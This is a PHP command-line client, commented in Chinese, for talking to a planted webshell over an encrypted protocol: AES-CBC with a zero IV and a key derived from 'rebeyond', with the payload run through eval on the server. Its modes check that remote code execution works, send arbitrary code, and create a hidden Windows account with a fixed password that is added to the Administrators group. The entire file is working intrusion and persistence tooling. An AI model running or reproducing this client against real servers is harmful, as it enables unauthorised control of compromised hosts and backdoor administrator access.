<?php
// 卡巴轮 PHP 协议客户端：PONG / 建号 双模式
// 协议（FreeShellPaneController.genPhp 实证）：body = base64(AES-128-CBC(key, 零IV, PKCS7)("func|params"))
// shell 解出 params 后 eval（assert/create_function/变量函数/invoke 四执行器等价），响应不加密
// 用法: php kaba_php.php pong   <url>
//       php kaba_php.php adduser <url> <用户名>
$mode = $argv[1] ?? '';
$url  = $argv[2] ?? '';
$key = substr(md5("rebeyond"), 0, 16);
$zeroIV = str_repeat(chr(0), 16);

function send($url, $plain, $key, $zeroIV) {
    $body = base64_encode(openssl_encrypt($plain, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $zeroIV));
    $ctx = stream_context_create(array("http" => array(
        "method" => "POST",
        "header" => "Content-Type: application/x-www-form-urlencoded\r\n",
        "content" => $body,
        "timeout" => 25,
        "ignore_errors" => true,
    )));
    return @file_get_contents($url, false, $ctx);
}

if ($mode === "pong") {
    $resp = send($url, "x|echo 'PONGKABA31337';", $key, $zeroIV);
    echo "resp=" . var_export($resp, true) . "\n";
    echo (strpos((string)$resp, "PONGKABA31337") !== false)
        ? "[PASS] PHP 协议链路通（AES-CBC零IV+base64 → eval 执行器）\n"
        : "[FAIL]\n";
} elseif ($mode === "raw") {
    // 原样发送 params（诊断用）
    $resp = send($url, "x|" . ($argv[3] ?? ""), $key, $zeroIV);
    echo "resp=" . var_export($resp, true) . "\n";
} elseif ($mode === "adduser") {
    $user = $argv[3] ?? "t_ks_php";
    $code = "\$u=new COM('WinNT://.,computer');\$nu=\$u->Create('user','{$user}');"
          . "\$nu->SetPassword('Test1234!');\$nu->SetInfo();"
          . "\$g=new COM('WinNT://./Administrators,group');"
          . "\$g->Add('WinNT://./{$user},user');\$g->SetInfo();"
          . "echo 'USER-CREATED GROUP-ADDED';";
    $resp = send($url, "x|" . $code, $key, $zeroIV);
    echo "resp=" . var_export($resp, true) . "\n";
    echo (strpos((string)$resp, "USER-CREATED GROUP-ADDED") !== false)
        ? "[PASS] {$user} 建号+入组（COM/ADSI 通道）\n"
        : "[FAIL]\n";
} else {
    fwrite(STDERR, "用法: php kaba_php.php pong|adduser <url> [用户名]\n");
    exit(1);
}
